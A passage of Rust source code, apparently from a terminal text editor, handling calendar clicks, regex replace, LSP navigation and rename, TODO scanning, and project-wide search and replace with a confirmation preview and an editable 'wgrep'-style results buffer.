        // The calendar is the month header on top and the day grid beneath. Row 0
        // is the month header carrying the `◀`/`▶` nav arrows (`◀` at column 0,
        // `▶` at column 20).
        if rel_y == 0 {
            let moved = if rel_x == 0 {
                self.calendar.prev_month()
            } else if rel_x == 20 {
                self.calendar.next_month()
            } else {
                Ok(())
            };
            if let Err(e) = moved {
                self.messages
                    .error(t!("msg.command_failed", error = e.to_string()).to_string());
            }
            return;
        }
        // The weekday header is row 1 and the week rows start at row 2, each day
        // cell three columns wide. Clicking a day inserts it.
        let text = if rel_y >= 2 {
            let week = usize::from(rel_y.minus(2));
            let col = usize::from(rel_x.quot(3));
            self.calendar
                .grid_from(self.calendar_first_weekday())
                .weeks
                .get(week)
                .and_then(|w| w.get(col).copied())
                .flatten()
                .and_then(|d| self.calendar.format_day(d, Self::locale_date_pattern()))
        } else {
            None
        };
        if let Some(text) = text {
            let area = self.editor_view();
            self.editor.insert_str(&text, area);
        }
    }

    /// Replace every match of the Find box's pattern in the active buffer in one step (the
    /// replacement may use capture groups when regex mode is on) and report the count in the
    /// Find box. A bad regex is reported there instead.
    fn replace_all(&mut self) {
        let Some(sb) = self.search.as_mut() else {
            return;
        };
        let Some(pat) = sb.pattern() else {
            return;
        };
        let re = match Regex::new(&pat) {
            Ok(r) => r,
            Err(e) => {
                sb.status = t!("msg.bad_regex", error = e).to_string();
                return;
            }
        };
        let use_regex = sb.flags.contains(SearchFlags::REGEX);
        let replacement = sb.replace.clone();
        let Some(tab) = self.editor.active_tab_mut() else {
            return;
        };
        let text = tab.text();
        let (new_text, count) = crate::find_panel::replace_all(&text, &re, use_regex, &replacement);
        tab.editor.set_content(&new_text);
        tab.editor.remove_marks();
        tab.dirty = true;
        tab.preview = false;
        sb.status = t!("status.replaced", count = count).to_string();
    }

    // ----- workspace-wide search / replace ---------------------------------

    /// Request the implementation(s) of the symbol under the cursor (LSP).
    fn goto_implementation(&mut self) {
        if let Some(path) = self.active_path()
            && self.lsp.handles(&path)
        {
            let (line, character) = self.cursor_lsp_position(&path);
            self.lsp.request_implementation(&path, line, character);
        } else {
            self.status = t!("status.lsp_inactive").to_string();
        }
    }

    /// Org → Contacts dispatcher. Returns `true` if it handled `action`.
    fn contacts_action(&mut self, action: &str) -> bool {
        if let Some(key) = action.strip_prefix("org.contacts.field.") {
            self.insert_content(&crate::org_contacts::field_line(key));
            return true;
        }
        match action {
            "org.capture.contact" => self.start_capture_by_key("c"),
            "org.contacts.find" => self.contacts_buffer(crate::org_contacts::directory),
            "org.contacts.birthdays" => self.contacts_buffer(crate::org_contacts::birthdays),
            "org.contacts.vcard" => self.contacts_buffer(crate::org_contacts::to_vcard),
            "org.contacts.link_complete" => {
                if !self.maybe_complete_org_contact_link() {
                    self.status = t!("status.org_contacts_link_no_context").to_string();
                }
            }
            _ => return false,
        }
        true
    }

    /// Compile a cross-file contacts view with `f` (over every project `.org`
    /// file) into a new buffer.
    fn contacts_buffer(&mut self, f: fn(&[(String, String)]) -> String) {
        let files = self.roam_node_files();
        let buffer = f(&files);
        self.editor.new_tab_with_content(&buffer);
    }

    /// Go-menu navigation dispatcher. Returns `true` if it handled `action`.
    fn go_action(&mut self, action: &str) -> bool {
        let area = self.editor_view();
        match action {
            "nav.goto_declaration" => self.goto_declaration(),
            "nav.next_issue" => self.goto_diagnostic(true),
            "nav.prev_issue" => self.goto_diagnostic(false),
            "go.next_error" => self.goto_task_problem(true),
            "go.prev_error" => self.goto_task_problem(false),
            "nav.line_next" => self.editor.cursor_line_down(area),
            "nav.line_prev" => self.editor.cursor_line_up(area),
            "nav.goto_paragraph" => {
                self.prompt = Some(Prompt::new(
                    PromptKind::GotoParagraph,
                    t!("prompt.goto_paragraph").to_string(),
                ));
            }
            "nav.para_next" => self.editor.cursor_paragraph_next(area),
            "nav.para_prev" => self.editor.cursor_paragraph_prev(area),
            "nav.goto_section" => {
                self.prompt = Some(Prompt::new(
                    PromptKind::GotoSection,
                    t!("prompt.goto_section").to_string(),
                ));
            }
            "nav.section_next" => self.editor.cursor_section_next(area),
            "nav.section_prev" => self.editor.cursor_section_prev(area),
            "nav.sentence_start" => self.editor.cursor_sentence_start(area),
            "nav.sentence_end" => self.editor.cursor_sentence_end(area),
            "nav.sentence_next" => self.editor.cursor_sentence_next(area),
            "nav.sentence_prev" => self.editor.cursor_sentence_prev(area),
            "nav.goto_sentence" => {
                self.prompt = Some(Prompt::new(
                    PromptKind::GotoSentence,
                    t!("prompt.goto_sentence").to_string(),
                ));
            }
            "nav.word_start" => self.editor.cursor_word_start(area),
            "nav.word_end" => self.editor.cursor_word_end(area),
            "nav.word_next" => self.editor.cursor_word_next(area),
            "nav.word_prev" => self.editor.cursor_word_prev(area),
            "nav.goto_word" => {
                self.prompt = Some(Prompt::new(
                    PromptKind::GotoWord,
                    t!("prompt.goto_word").to_string(),
                ));
            }
            "nav.matching_tag" => self.goto_matching_tag(),
            "nav.goto_percent" => {
                self.prompt = Some(Prompt::new(
                    PromptKind::GotoPercent,
                    t!("prompt.goto_percent").to_string(),
                ));
            }
            "nav.goto_byte" => {
                self.prompt = Some(Prompt::new(
                    PromptKind::GotoByte,
                    t!("prompt.goto_byte").to_string(),
                ));
            }
            _ => return false,
        }
        true
    }

    /// Jump to the Nth word/sentence/paragraph/section from a submitted number.
    fn accept_goto_number(&mut self, kind: PromptKind, input: &str) {
        let Ok(n) = input.trim_end_matches('%').parse::<usize>() else {
            return;
        };
        let area = self.editor_view();
        match kind {
            PromptKind::GotoParagraph => self.editor.goto_paragraph(n, area),
            PromptKind::GotoSentence => self.editor.goto_sentence(n, area),
            PromptKind::GotoWord => self.editor.goto_word(n, area),
            PromptKind::GotoPercent => self.editor.goto_percent(n, area),
            PromptKind::GotoByte => self.editor.goto_byte(n, area),
            _ => self.editor.goto_section(n, area),
        }
    }

    /// Go to the declaration of the symbol under the cursor (LSP).
    fn goto_declaration(&mut self) {
        if let Some(path) = self.active_path()
            && self.lsp.handles(&path)
        {
            let (line, character) = self.cursor_lsp_position(&path);
            self.lsp.request_declaration(&path, line, character);
        } else {
            self.status = t!("status.lsp_inactive").to_string();
        }
    }

    /// Request the type definition of the symbol under the cursor (LSP).
    fn goto_type_definition(&mut self) {
        if let Some(path) = self.active_path()
            && self.lsp.handles(&path)
        {
            let (line, character) = self.cursor_lsp_position(&path);
            self.lsp.request_type_definition(&path, line, character);
        } else {
            self.status = t!("status.lsp_inactive").to_string();
        }
    }

    /// Request all references to the symbol under the cursor (LSP).
    fn find_references(&mut self) {
        if let Some(path) = self.active_path()
            && self.lsp.handles(&path)
        {
            let (line, character) = self.cursor_lsp_position(&path);
            self.lsp.request_references(&path, line, character);
        } else {
            self.status = t!("status.lsp_inactive").to_string();
        }
    }

    /// Begin an LSP rename: capture the cursor position and ask the server
    /// whether this position can be renamed at all (`prepareRename`, T134
    /// audit) before opening the prompt — [`Self::open_lsp_rename_prompt`]
    /// actually shows it, once [`crate::lsp::LspEvent::RenamePrepared`]
    /// answers.
    fn begin_lsp_rename(&mut self) {
        let Some(path) = self.active_path() else {
            self.status = t!("status.lsp_inactive").to_string();
            return;
        };
        if !self.lsp.handles(&path) {
            self.status = t!("status.lsp_inactive").to_string();
            return;
        }
        let (line, character) = self.cursor_lsp_position(&path);
        self.rename_at = Some((path.clone(), line, character));
        self.lsp.request_prepare_rename(&path, line, character);
    }

    /// Open the rename prompt, seeded with `seed` — the server's own
    /// `prepareRename` placeholder when it gave one, else the host's
    /// word-under-cursor guess. Called from [`Self::poll_lsp`] once
    /// [`crate::lsp::LspEvent::RenamePrepared`] confirms the position is
    /// renameable.
    fn open_lsp_rename_prompt(&mut self, seed: Option<String>) {
        let seed = seed.unwrap_or_else(|| self.symbol_under_cursor().unwrap_or_default());
        self.prompt = Some(
            Prompt::new(PromptKind::LspRename, t!("prompt.lsp_rename").to_string())
                .with_input(seed),
        );
    }

    /// Request the linked-editing ranges at the cursor (LSP).
    fn request_linked_editing(&mut self) {
        if let Some(path) = self.active_path()
            && self.lsp.handles(&path)
        {
            self.lsp_sync_active(); // T652: ask about the text as it is now
            let (line, character) = self.cursor_lsp_position(&path);
            self.lsp.request_linked_editing(&path, line, character);
        } else {
            self.status = t!("status.lsp_inactive").to_string();
        }
    }

    /// Replace every captured linked-editing range with `text` (highest offset
    /// first so earlier offsets stay valid).
    fn apply_linked_edit(&mut self, text: &str) {
        let Some(mut ranges) = self.linked_ranges.take() else {
            return;
        };
        ranges.sort_by_key(|&(s, _)| std::cmp::Reverse(s));
        let Some(t) = self.editor.active_tab_mut() else {
            return;
        };
        let mut chars: Vec<char> = t.editor.get_content().chars().collect();
        for (s, e) in ranges {
            let (a, b) = (s.min(chars.len()), e.min(chars.len()));
            if a <= b {
                chars.splice(a..b, text.chars());
            }
        }
        let new: String = chars.into_iter().collect();
        let caret = t.editor.get_cursor().min(new.chars().count());
        t.editor.set_content(&new);
        t.editor.set_cursor(caret);
        t.dirty = true;
        t.preview = false;
        self.status = t!("status.linked_edited").to_string();
    }

    /// Request the document symbols (outline) for the active file (LSP).
    fn request_document_symbols(&mut self) {
        if let Some(path) = self.active_path()
            && self.lsp.handles(&path)
        {
            self.lsp.request_document_symbols(&path);
        } else {
            self.status = t!("status.lsp_inactive").to_string();
        }
    }

    /// `path` relative to the workspace root, as a result list shows it, or
    /// `path` itself outside the root. A language server reports canonical
    /// paths, so a root opened through a symlink (macOS's `/var` is
    /// `/private/var`) is matched by its real path too; otherwise every row
    /// showed the whole absolute path, crowding out the line it names.
    pub(crate) fn root_relative(&self, path: &Path) -> String {
        self.path_under_root(path)
            .as_deref()
            .unwrap_or(path)
            .to_string_lossy()
            .into_owned()
    }

    /// Show document symbols (all in the active file) in the static-results panel.
    fn show_document_symbols(&mut self, syms: &[(u32, u32, String)]) {
        let Some(path) = self.active_path() else {
            return;
        };
        let encoding = self.lsp.encoding_for(&path);
        let mut rows: Vec<lsp_dap::LspRow> = syms
            .iter()
            .map(|(line, character, name)| {
                let rel = self.root_relative(&path);
                let origin = lsp_dap::LspRowOrigin::new(&path, *line, *character, encoding);
                let line1 = origin.line1();
                let hit = Hit {
                    path: path.clone(),
                    rel,
                    line: line1,
                    col: origin.raw_col1(),
                    display: format!("{name}  :{line1}"),
                    text: name.clone(),
                };
                (hit, Some(origin))
            })
            .collect();
        if rows.is_empty() {
            self.status = t!("status.no_symbols").to_string();
            return;
        }
        rows.sort_by_key(|(h, _)| h.line);
        let mut ps = WorkspaceSearch::new(false);
        ps.flags.insert(WorkspaceFlags::STATIC_RESULTS);
        ps.title = Some(t!("ui.results_document_symbols").to_string());
        ps.status = t!("status.symbols_n", n = rows.len()).to_string();
        self.show_lsp_rows(ps, rows);
    }

    /// Show workspace symbols in the static-results panel (Enter jumps).
    fn show_workspace_symbols(&mut self, syms: &[(PathBuf, u32, u32, String)]) {
        let mut rows: Vec<lsp_dap::LspRow> = syms
            .iter()
            .map(|(path, line, character, name)| {
                let rel = self.root_relative(path);
                let encoding = self.reply_encoding(path);
                let origin = lsp_dap::LspRowOrigin::new(path, *line, *character, encoding);
                let line1 = origin.line1();
                let hit = Hit {
                    path: path.clone(),
                    rel: rel.clone(),
                    line: line1,
                    col: origin.raw_col1(),
                    display: format!("{name}  {rel}:{line1}"),
                    text: name.clone(),
                };
                (hit, Some(origin))
            })
            .collect();
        let from = self.active_path();
        let note = from.as_ref().and_then(|p| self.lsp_readiness_notice(p));
        if rows.is_empty() {
            // An empty answer from a server that is not ready is not "none".
            self.status = match note {
                Some(note) => format!("{} {note}", t!("status.no_symbols")),
                None => t!("status.no_symbols").to_string(),
            };
            return;
        }
        rows.sort_by(|a, b| a.0.display.cmp(&b.0.display));
        let mut ps = WorkspaceSearch::new(false);
        ps.flags.insert(WorkspaceFlags::STATIC_RESULTS);
        ps.title = Some(t!("ui.results_workspace_symbols").to_string());
        ps.status = t!("status.symbols_n", n = rows.len()).to_string();
        self.show_lsp_rows(ps, rows);
        self.lsp_symbols_from = from;
    }

    /// Show LSP reference locations in the static-results panel (Enter jumps).
    fn show_references(&mut self, locs: &[(PathBuf, u32, u32)]) {
        let mut rows: Vec<lsp_dap::LspRow> = locs
            .iter()
            .map(|(path, line, character)| {
                let rel = self.root_relative(path);
                let encoding = self.reply_encoding(path);
                let origin = lsp_dap::LspRowOrigin::new(path, *line, *character, encoding);
                let line1 = origin.line1();
                let hit = Hit {
                    path: path.clone(),
                    rel: rel.clone(),
                    line: line1,
                    col: origin.raw_col1(),
                    display: format!("{rel}:{line1}"),
                    text: String::new(),
                };
                (hit, Some(origin))
            })
            .collect();
        if rows.is_empty() {
            self.status = t!("status.no_references").to_string();
            return;
        }
        rows.sort_by(|a, b| a.0.display.cmp(&b.0.display));
        let mut ps = WorkspaceSearch::new(false);
        ps.flags.insert(WorkspaceFlags::STATIC_RESULTS);
        ps.title = Some(t!("ui.results_references").to_string());
        ps.status = t!("status.references_n", n = rows.len()).to_string();
        self.show_lsp_rows(ps, rows);
    }

    /// Go to the definition of the symbol under the cursor: ask the language server when one
    /// handles the file, otherwise fall back to a keyword-based text search of the indexed
    /// workspace. One hit jumps straight there; several open a static result list.
    fn goto_definition(&mut self) {
        if let Some(path) = self.active_path()
            && self.lsp.handles(&path)
        {
            let (line, character) = self.cursor_lsp_position(&path);
            self.lsp.request_definition(&path, line, character);
            return;
        }
        let Some(symbol) = self.symbol_under_cursor() else {
            self.messages.warn(t!("msg.no_symbol"));
            return;
        };
        self.build_file_index();
        let hits = self.find_definitions(&symbol);
        match hits.as_slice() {
            [] => self
                .messages
                .warn(t!("msg.no_definition", symbol = symbol).to_string()),
            [first] => {
                let (path, line, col) = (first.path.clone(), first.line, first.col);
                self.with_jump(|s| {
                    if s.open_target(&path) {
                        let area = s.editor_view();
                        s.editor.goto(line, Some(col), area);
                    }
                    s.focus = Focus::Editor;
                });
                self.status = t!("status.definition_of", symbol = symbol).to_string();
            }
            _ => {
                let n = hits.len();
                let mut ps = WorkspaceSearch::new(false);
                ps.query.clone_from(&symbol);
                ps.flags.insert(WorkspaceFlags::STATIC_RESULTS);
                ps.hits = hits;
                ps.status = t!("status.definitions_n", n = n, symbol = symbol).to_string();
                self.workspace_search = Some(ps);
            }
        }
    }

    /// Every comment tag in the project's indexed files (which honor
    /// `.gitignore`), capped at 2,000. Paths in the items are relative to the
    /// project root.
    pub(crate) fn collect_todos(&self) -> Vec<crate::todo_tree::Item> {
        let tags = crate::todo_tree::DEFAULT_TAGS;
        let query = ToolQuery::any_of(tags).max_filesize(crate::authority::MAX_TEXT_BYTES);
        let mut items = Vec::new();
        self.scan_index(&query, remote_search::Source::Disk, &|_| true, |line| {
            // `scan` is line-by-line, so one line at a time finds the same
            // tags; only its line number needs restoring.
            items.extend(
                crate::todo_tree::scan(line.rel, line.text, tags)
                    .into_iter()
                    .map(|mut it| {
                        it.line = line.number;
                        it
                    }),
            );
            if items.len() >= 2000 {
                items.truncate(2000);
                ControlFlow::Break(())
            } else {
                ControlFlow::Continue(())
            }
        });
        items
    }

    /// Scan the project's files for comment tags (TODO / FIXME / HACK / XXX /
    /// BUG / NOTE) and list them in the static-results search overlay; Enter jumps
    /// to the match. Uses the file index (which honors `.gitignore`).
    fn open_todo_finder(&mut self) {
        let mut hits: Vec<Hit> = self
            .collect_todos()
            .into_iter()
            .map(|it| {
                let rel = it.file;
                Hit {
                    path: self.root.join(&rel),
                    display: format!("{rel}:{}: {}", it.line, it.text),
                    rel,
                    line: it.line,
                    col: it.col,
                    text: it.text,
                }
            })
            .collect();
        if hits.is_empty() {
            self.status = t!("status.no_todos").to_string();
            return;
        }
        hits.sort_by(|a, b| a.display.cmp(&b.display));
        let mut ps = WorkspaceSearch::new(false);
        ps.flags.insert(WorkspaceFlags::STATIC_RESULTS);
        ps.title = Some(t!("ui.results_todos").to_string());
        ps.status = t!("status.todos_n", n = hits.len()).to_string();
        ps.hits = hits;
        self.workspace_search = Some(ps);
    }

    /// The identifier (alphanumeric/underscore word) under the cursor.
    fn symbol_under_cursor(&self) -> Option<String> {
        let tab = self.editor.active_tab()?;
        if tab.is_image() {
            return None;
        }
        symbol_at(tab.editor.code_ref().rope(), tab.editor.get_cursor())
    }

    /// Heuristic definition search for `symbol` across the workspace index and open buffers:
    /// matches a definition-introducing keyword of a common language (`fn`, `def`, `class`,
    /// `struct`, ...) or a C `#define` followed by the symbol, capped at 200 hits. Used when no
    /// language server answers.
    fn find_definitions(&self, symbol: &str) -> Vec<Hit> {
        let esc = regex::escape(symbol);
        // Definition-introducing keywords across common languages.
        let kw = "fn|func|function|def|class|struct|enum|trait|interface|type|\
                  const|let|var|val|static|mod|namespace|package|macro_rules!";
        let pat = format!(r"(?:\b(?:{kw})\s+{esc}\b|#define\s+{esc}\b)");
        let Ok(re) = Regex::new(&pat) else {
            return Vec::new();
        };
        let query = remote_search::buffers_query(ToolQuery::regex_only(pat));
        let mut hits = Vec::new();
        self.scan_index(&query, remote_search::Source::Buffers, &|_| true, |line| {
            if !re.is_match(line.text) {
                return ControlFlow::Continue(());
            }
            let byte = line.text.find(symbol).unwrap_or(0);
            let col = (line.text.get(..byte).unwrap_or("").chars().count()).plus(1);
            let clipped: String = line.text.trim_start().chars().take(120).collect();
            hits.push(Hit {
                path: line.path.to_path_buf(),
                rel: line.rel.to_string(),
                line: line.number,
                col,
                display: format!("{}:{}: {clipped}", line.rel, line.number),
                text: clipped,
            });
            if hits.len() >= 200 {
                ControlFlow::Break(())
            } else {
                ControlFlow::Continue(())
            }
        });
        hits
    }

    /// The workspace search panel's current hits; empty when the panel is
    /// closed. For benches and integration tests (T830).
    #[must_use]
    pub fn workspace_search_hits(&self) -> &[Hit] {
        self.workspace_search
            .as_ref()
            .map_or(&[], |p| p.hits.as_slice())
    }

    /// Open the project-wide search panel (in replace mode when `replacing`), refreshing the
    /// file index and running the (empty) search first.
    fn open_workspace_search(&mut self, replacing: bool) {
        self.picker_preview_cache = None;
        self.build_file_index();
        self.workspace_search = Some(WorkspaceSearch::new(replacing));
        self.run_workspace_search();
    }

    /// The current text for a path: the open buffer if one points at it (so
    /// unsaved edits are searched), otherwise the file on disk.
    fn current_text(&self, path: &Path) -> Option<String> {
        let auth = crate::authority::current();
        let canon = auth
            .canonicalize(path)
            .unwrap_or_else(|_| path.to_path_buf());
        if let Some(tab) = self
            .editor
            .tabs
            .iter()
            .find(|t| t.path.as_deref() == Some(canon.as_path()))
        {
            return Some(tab.text());
        }
        let meta = auth.metadata(path).ok()?;
        if meta.len > 2_000_000 {
            return None; // skip very large files
        }
        auth.read_to_string_guarded(path).ok()
    }

    /// Re-run the project search for the panel's current pattern and replace its hits, on
    /// this thread: for one-off refreshes (after a replace, or when a caller needs the hits
    /// at once). Keystrokes use [`App::request_workspace_search`], which scans in the
    /// background (T869). Static result lists (definitions, references) are never
    /// re-searched; an empty or invalid pattern clears the hits and sets a status line.
    pub(super) fn run_workspace_search(&mut self) {
        let Some((query, filter, re)) = self.workspace_search_plan() else {
            return;
        };
        let auth = crate::authority::current();
        let mut hits: Vec<Hit> = Vec::new();
        let files = workspace_search_job::collect_hits(
            &self.live_scan(&*auth),
            &query,
            &filter,
            &re,
            &mut |hit| hits.push(hit),
        );
        if let Some(p) = self.workspace_search.as_mut() {
            p.status = workspace_search_job::summary(hits.len(), files);
            if p.selected >= hits.len() {
                p.selected = hits.len().minus(1);
            }
            p.hits = hits;
        }
    }

    /// What a search of the panel's current pattern scans for: the tool
    /// query, the path filter and the compiled pattern. `None` when there
    /// is nothing to scan (no panel, a static list, a pattern too short,
    /// which clears the hits, or an invalid one, which says so). Either way
    /// a background search still running is dropped, so its hits never land
    /// (T869).
    fn workspace_search_plan(
        &mut self,
    ) -> Option<(ToolQuery, crate::find_panel::PathFilter, Regex)> {
        // Static result lists (e.g. go-to-definition) are not re-searched.
        let ps = self.workspace_search.as_mut()?;
        if ps.flags.contains(WorkspaceFlags::STATIC_RESULTS) {
            return None;
        }
        self.workspace_search_job = None;
        let Some(pat) = ps.pattern() else {
            ps.hits.clear();
            ps.selected = 0;
            ps.status = t!("status.workspace_search_prompt").into();
            return None;
        };
        let re = match Regex::new(&pat) {
            Ok(r) => r,
            Err(e) => {
                ps.status = t!("msg.bad_regex", error = e).to_string();
                return None;
            }
        };
        let query = remote_search::buffers_query(ToolQuery::search(
            &ps.query,
            ps.flags.contains(WorkspaceFlags::REGEX),
            ps.flags.contains(WorkspaceFlags::CASE_SENSITIVE),
        ));
        Some((query, ps.path_filter(), re))
    }

    /// **Alt+Enter** in the replace panel: plan a project-wide replace (see
    /// [`App::plan_text_replace`]) and open its preview.
    fn workspace_replace_all(&mut self) {
        self.plan_text_replace(None);
    }

    /// Plan a project-wide replace: compute the new text of each target but
    /// write nothing, then open the confirmation overlay listing every file
    /// with its count. Nothing touches disk until the user confirms (see
    /// `apply_replace_confirm`). Returns whether a preview opened.
    ///
    /// The scope is every eligible file (T864, PQ-04): every indexed file
    /// the panel's path filter allows and whose current text has a matching
    /// line, found by a scan of its own, never the panel's hits, which stop
    /// at their 5,000-row display cap. `only` narrows it to those paths
    /// (a refreshed preview of targets that changed since the last one).
    pub(super) fn plan_text_replace(&mut self, only: Option<&[PathBuf]>) -> bool {
        let Some(ps) = self.workspace_search.as_mut() else {
            return false;
        };
        if !ps.flags.contains(WorkspaceFlags::REPLACING) {
            return false;
        }
        let Some(pat) = ps.pattern() else {
            return false;
        };
        let re = match Regex::new(&pat) {
            Ok(r) => r,
            Err(e) => {
                ps.status = t!("msg.bad_regex", error = e).to_string();
                return false;
            }
        };
        let use_regex = ps.flags.contains(WorkspaceFlags::REGEX);
        let replacement = ps.replace.clone();
        let paths = if let Some(only) = only {
            only.to_vec()
        } else {
            let filter = ps.path_filter();
            let query = remote_search::buffers_query(ToolQuery::search(
                &ps.query,
                use_regex,
                ps.flags.contains(WorkspaceFlags::CASE_SENSITIVE),
            ));
            self.text_replace_scope(&filter, &query, &re)
        };

        // Compute (but do not yet write) the replacement for each file, so the
        // user can preview and confirm before anything touches disk.
        let mut plan: Vec<(PathBuf, String)> = Vec::new();
        let mut review = ReplaceReview::new(
            ReviewOrigin::Text,
            only.is_none() && self.file_index_incomplete(),
        );
        let mut lines: Vec<String> = Vec::new();
        let mut replaced = 0usize;
        for path in &paths {
            let Some(content) = self.replace_source(path) else {
                continue;
            };
            let (new, count) =
                crate::find_panel::replace_all(&content, &re, use_regex, &replacement);
            if count == 0 || new == content {
                continue;
            }
            lines.push(format!("{} ({count})", self.root_relative(path)));
            review.push(count, &content);
            plan.push((path.clone(), new));
            replaced = replaced.plus(count);
        }
        if plan.is_empty() {
            if only.is_none()
                && let Some(p) = self.workspace_search.as_mut()
            {
                p.status = t!("status.replaced_in_files", replaced = 0, files = 0).to_string();
            }
            return false;
        }
        self.replace_confirm = Some(ReplaceConfirm {
            plan,
            replaced,
            lines,
            scroll: 0,
        });
        self.replace_review = Some(review);
        true
    }

    /// Every indexed file the panel `ps`'s path filter allows with a line
    /// `re` matches, in index order, from the files' current text (open
    /// buffers included). The in-process scan reads the whole index; a
    /// remote authority is read file by file, since its search tool stops
    /// after a fixed number of lines.
    fn text_replace_scope(
        &self,
        filter: &crate::find_panel::PathFilter,
        query: &ToolQuery,
        re: &Regex,
    ) -> Vec<PathBuf> {
        let allow = |rel: &str| filter.allows(&rel.replace('\\', "/"));
        let mut seen: std::collections::HashSet<PathBuf> = std::collections::HashSet::new();
        let mut paths: Vec<PathBuf> = Vec::new();
        let mut visit = |line: &remote_search::IndexLine<'_>| {
            if !seen.contains(line.path)
                && crate::find_panel::next_match(line.text, re, 0).is_some()
            {
                seen.insert(line.path.to_path_buf());
                paths.push(line.path.to_path_buf());
            }
            ControlFlow::Continue(())
        };
        if crate::authority::current().is_local() {
            self.scan_index(query, remote_search::Source::Buffers, &allow, &mut visit);
        } else {
            self.scan_index_sequential(remote_search::Source::Buffers, &allow, &mut visit);
        }
        paths.sort();
        paths
    }

    /// Apply a confirmed project-wide replace: write every planned target
    /// that still holds the previewed text (see [`App::apply_reviewed`]),
    /// refresh the search, report what was really replaced, and offer the
    /// targets that changed since the preview again.
    fn apply_replace_confirm(&mut self) {
        let Some(rc) = self.replace_confirm.take() else {
            return;
        };
        let Some(review) = self.replace_review.take() else {
            return;
        };
        let applied = self.apply_reviewed(&rc.plan, &review);
        if self.workspace_search.is_some() {
            self.run_workspace_search();
        }
        let note = t!(
            "status.replaced_in_files",
            replaced = applied.replaced(),
            files = applied.files.len()
        )
        .to_string();
        if let Some(p) = self.workspace_search.as_mut() {
            p.status.clone_from(&note);
        }
        self.messages.info(note.clone());
        self.status = note;
        self.refresh_conflicted(review.origin, &applied.conflicted);
    }

    /// Handle a key in the project-wide replace preview: `y`/Enter applies,
    /// `n`/Esc cancels, arrows scroll the file list. When the plan's file
    /// list was incomplete (PQ-04), `y`/Enter only say so and `!` applies
    /// to the listed files deliberately.
    fn replace_confirm_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Char('y' | 'Y') | KeyCode::Enter
                if self.replace_review.as_ref().is_some_and(|r| r.partial) =>
            {
                let note = t!("ui.replace_partial_scope").to_string();
                if let Some(p) = self.workspace_search.as_mut() {
                    p.status.clone_from(&note);
                }
                self.status = note;
            }
            KeyCode::Char('y' | 'Y' | '!') | KeyCode::Enter => self.apply_replace_confirm(),
            KeyCode::Char('n' | 'N') | KeyCode::Esc => {
                self.replace_confirm = None;
                self.replace_review = None;
            }
            KeyCode::Up => {
                if let Some(rc) = self.replace_confirm.as_mut() {
                    rc.scroll = rc.scroll.minus(1);
                }
            }
            KeyCode::Down => {
                if let Some(rc) = self.replace_confirm.as_mut() {
                    rc.scroll = rc.scroll.plus(1).min(rc.lines.len().minus(1));
                }
            }
            _ => {}
        }
    }

    // ----- T211: editable search results ("wgrep"-style) ------------------

    /// The synthetic `path` a T211 editable search-results buffer carries --
    /// never a real file, so [`App::save`] can recognize the buffer by it
    /// and reroute to [`App::prepare_wgrep_confirm`] instead of trying to
    /// write a file literally named this.
    const WGREP_RESULTS_PATH: &str = "*search results*";

    /// **Alt+E** / `search.edit_results`: open the current workspace search's
    /// hits as a real, editable buffer (one line per hit, `rel:line: text`),
    /// closing the search panel itself so its keys stop capturing input.
    /// Saving the buffer (`Ctrl+S`) diffs it back against this baseline --
    /// see [`App::prepare_wgrep_confirm`]. A no-op when there's no search
    /// open, it has no hits, or the hits are a static list (go-to-definition,
    /// diagnostics, …) rather than a real text search.
    fn open_wgrep_results(&mut self) {
        let Some(ps) = self.workspace_search.as_ref() else {
            return;
        };
        if ps.hits.is_empty() || ps.flags.contains(WorkspaceFlags::STATIC_RESULTS) {
            return;
        }
        let baseline: Vec<WgrepBaseline> = ps
            .hits
            .iter()
            .map(|h| WgrepBaseline {
                rel: h.rel.clone(),
                path: h.path.clone(),
                line: h.line,
                text: h.text.clone(),
            })
            .collect();
        let content = ps.hits.iter().fold(String::new(), |mut acc, h| {
            acc.push_str(&h.display);
            acc.push('\n');
            acc
        });
        let count = ps.hits.len();
        self.workspace_search = None;
        self.new_tab_mut(&content).path = Some(PathBuf::from(Self::WGREP_RESULTS_PATH));
        self.focus = Focus::Editor;
        self.wgrep_baseline = Some(baseline);
        self.status = t!("status.wgrep_opened", count = count).to_string();
    }

    /// Whether the active tab is the open T211 editable search-results buffer.
    fn active_tab_is_wgrep_results(&self) -> bool {
        self.wgrep_baseline.is_some()
            && self.editor.active_tab().and_then(|t| t.path.as_deref())
                == Some(Path::new(Self::WGREP_RESULTS_PATH))
    }

    /// `Ctrl+S` on the editable search-results buffer: diff its current
    /// lines against `wgrep_baseline` and, if anything changed, open the
    /// same apply-and-confirm step `Tools → Search and Replace` uses (a
    /// summary of which files will change, `y`/Enter to write them,
    /// `n`/Esc to cancel). Each surviving buffer line is looked up by its
    /// own `rel:line:` prefix, not by position, so deleting a line simply
    /// skips that hit -- no bookkeeping needed -- and a line the user typed
    /// from scratch (not matching that shape at all) is ignored rather than
    /// misread. No-op with a status message when nothing changed.
    fn prepare_wgrep_confirm(&mut self) {
        self.plan_wgrep_confirm(None);
    }

    /// [`App::prepare_wgrep_confirm`]'s planner, returning whether a
    /// preview opened; `only` narrows it to those source files (a refreshed
    /// preview of files that changed since the last one, T864).
    pub(super) fn plan_wgrep_confirm(&mut self, only: Option<&[PathBuf]>) -> bool {
        let Some(baseline) = self.wgrep_baseline.as_ref() else {
            return false;
        };
        let Some(text) = self.editor.active_tab().map(Tab::text) else {
            return false;
        };
        let index: std::collections::HashMap<(&str, usize), &WgrepBaseline> = baseline
            .iter()
            .map(|b| ((b.rel.as_str(), b.line), b))
            .collect();
        // Group surviving, actually-changed lines by the file they belong to.
        let mut by_path: std::collections::BTreeMap<
            PathBuf,
            Vec<crate::workspace_search::LineEdit>,
        > = std::collections::BTreeMap::new();
        for line in text.lines() {
            let Some((rel, n, new_text)) = crate::workspace_search::parse_result_line(line) else {
                continue;
            };
            let Some(b) = index.get(&(rel, n)) else {
                continue;
            };
            if only.is_some_and(|o| !o.contains(&b.path)) {
                continue;
            }
            if new_text != b.text {
                by_path.entry(b.path.clone()).or_default().push(
                    crate::workspace_search::LineEdit {
                        line: n,
                        baseline: b.text.clone(),
                        new_text: new_text.to_string(),
                    },
                );
            }
        }
        let mut plan: Vec<(PathBuf, String)> = Vec::new();
        let mut lines: Vec<String> = Vec::new();
        let mut pending_edits: Vec<(PathBuf, usize, String)> = Vec::new();
        let mut review = ReplaceReview::new(ReviewOrigin::EditedResults, false);
        let mut edited = 0usize;
        let mut drifted = 0usize;
        for (path, changes) in by_path {
            let Some(content) = self.replace_source(&path) else {
                continue;
            };
            let rewrite = crate::workspace_search::rewrite_lines(&content, &changes);
